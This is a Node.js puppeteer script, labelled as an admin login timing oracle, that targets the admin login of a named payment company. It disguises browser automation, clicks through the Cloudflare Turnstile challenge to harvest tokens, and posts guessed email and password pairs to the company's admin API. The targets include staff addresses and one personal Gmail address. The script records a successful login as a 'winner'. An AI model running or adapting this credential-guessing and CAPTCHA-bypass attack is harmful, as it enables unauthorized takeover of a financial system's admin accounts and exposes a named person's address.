// R20c: admin login timing oracle on systemcontrol Turnstile (fresh token per attempt, 2 rounds x 5 emails).
const fs = require('fs');
const sleep = ms => new Promise(r => setTimeout(r, ms));
const LOG = []; function L(s) { LOG.push(String(s)); console.log(String(s)); }
const UAW = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36';
const PAIRS = [
  ['admin_tazipay', 'admin@tazipay.com', 'Tazipay@2026'],
  ['admin_tazipay', 'admin@tazipay.com', 'Admin@123'],
  ['support_tazipay', 'support@tazipay.com', 'Tazipay@2026'],
  ['support_tazipay', 'support@tazipay.com', 'Password@123'],
  ['philip_gmail', 'philipakinbolade@gmail.com', 'Tazipay@2026'],
  ['philip_gmail', 'philipakinbolade@gmail.com', 'Tazipay2026!'],
  ['hello_tazipay', 'hello@tazipay.com', 'Admin@123'],
  ['hello_tazipay', 'hello@tazipay.com', 'Tazipay@2026'],
  ['info_tazipay', 'info@tazipay.com', 'Admin@123'],
  ['info_tazipay', 'info@tazipay.com', 'Tazipay@2026'],
];
const PW = 'WrongPass!2026#x';
function findBrowsers() { return ['C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe'].filter(x => fs.existsSync(x)); }
async function getToken(page) { try { return await page.evaluate(() => { const inps = document.querySelectorAll('input[name="cf-turnstile-response"]'); for (const i of inps) if (i && i.value && i.value.length > 40) return i.value; let t = ''; try { t = (window.turnstile && window.turnstile.getResponse) ? (window.turnstile.getResponse() || '') : ''; } catch (e) {} return (t && t.length > 40) ? t : ''; }); } catch (e) { return ''; } }
async function poke(page) { try { for (const el of await page.$$('iframe[src*="challenges.cloudflare.com"]')) { const b = await el.boundingBox(); if (b && b.width > 20) { const x = b.x + Math.min(b.width * 0.25, 80), y = b.y + b.height / 2; await page.mouse.move(x - 30, y - 10, { steps: 4 }); await page.mouse.move(x, y, { steps: 8 }); await page.mouse.down(); await sleep(70); await page.mouse.up(); await sleep(350); } } } catch (e) {} for (const f of page.frames()) { if (!/challenges\.cloudflare\.com/.test(f.url())) continue; try { await f.evaluate(() => { const c = document.querySelector('input[type=checkbox]') || document.querySelector('#challenge-stage') || document.querySelector('label'); if (c) c.click(); }); } catch (e) {} } }
async function waitToken(page, budgetMs, tag) { const t0 = Date.now(); let i = 0; while (Date.now() - t0 < budgetMs) { await sleep(1500); i++; const t = await getToken(page); if (t) { L('TOKEN ' + tag + ' len=' + t.length + ' t=' + new Date().toISOString().slice(11, 19)); return t; } if (i % 3 === 1) await poke(page); } L('NO_TOKEN ' + tag); return ''; }
async function resetWidget(page) { try { return await page.evaluate(() => { try { if (window.turnstile && window.turnstile.reset) { window.turnstile.reset(); return 'reset'; } return 'noapi'; } catch (e) { return 'err'; } }); } catch (e) { return 'evalerr'; } }
async function login(email, pw, tok) {
  const t0 = Date.now();
  try {
    const res = await fetch('https://secureapi.tazipay.com/admin/auth/login', { method: 'POST', headers: { 'Content-Type': 'application/json', 'Accept': 'application/json', 'Origin': 'https://systemcontrol.tazipay.com', 'Referer': 'https://systemcontrol.tazipay.com/', 'User-Agent': UAW }, body: JSON.stringify({ email, password: pw, turnstileToken: tok }), signal: AbortSignal.timeout(20000) });
    const tx = await res.text();
    return { ms: Date.now() - t0, status: res.status, body: tx.slice(0, 160) };
  } catch (e) { return { ms: Date.now() - t0, status: 0, body: 'ERR ' + String(e).slice(0, 100) }; }
}
(async () => {
  const out = { k: 'r20c', ts: new Date().toISOString(), attempts: [] };
  let browser;
  try {
    const puppeteer = require('puppeteer-core');
    browser = await puppeteer.launch({ executablePath: findBrowsers()[0], headless: false, defaultViewport: null, protocolTimeout: 180000, args: ['--no-sandbox', '--disable-blink-features=AutomationControlled', '--window-size=1366,900', '--no-first-run', '--no-default-browser-check'] });
    L('LAUNCH ' + (await browser.version()));
    const page = await browser.newPage(); try { await page.setViewport({ width: 1366, height: 900 }); } catch (e) {}
    await page.evaluateOnNewDocument(() => { try { Object.defineProperty(navigator, 'webdriver', { get: () => false }); } catch (e) {} });
    await page.goto('https://systemcontrol.tazipay.com/login?r=' + Date.now(), { waitUntil: 'load', timeout: 60000 });
    await sleep(2000);
    let tok = await waitToken(page, 80000, 't0');
    for (let i = 0; i < PAIRS.length; i++) {
      const [tag, em, pw] = PAIRS[i];
      if (i > 0) { const rw = await resetWidget(page); tok = await waitToken(page, 45000, 'p' + i); if (!tok) { try { await page.reload({ waitUntil: 'load', timeout: 60000 }); } catch (e) {} await sleep(2500); tok = await waitToken(page, 80000, 'rl' + i); } L('reset ' + rw + ' tok=' + tok.length); }
      if (!tok) { out.attempts.push({ i, tag, email: em, password: pw, status: -1, ms: -1, body: 'NOTOKEN' }); continue; }
      const r = await login(em, pw, tok);
      out.attempts.push({ i, tag, email: em, password: pw, ms: r.ms, status: r.status, body: r.body });
      L('CAND ' + i + ' ' + tag + ' ' + em + ' / ' + pw + ' -> ' + r.ms + 'ms ' + r.status + ' ' + r.body.slice(0, 120));
      await sleep(400);
      if (r.status === 200) { out.winner = { email: em, password: pw, body: r.body }; break; }
    }
  } catch (e) { L('ERR ' + String(e).slice(0, 250)); out.err = String(e).slice(0, 250); }
  try { if (browser) await browser.close(); } catch (e) {}
  out.log = LOG.slice(-40);
  console.log('===R20CRESULT===' + JSON.stringify(out));
})();
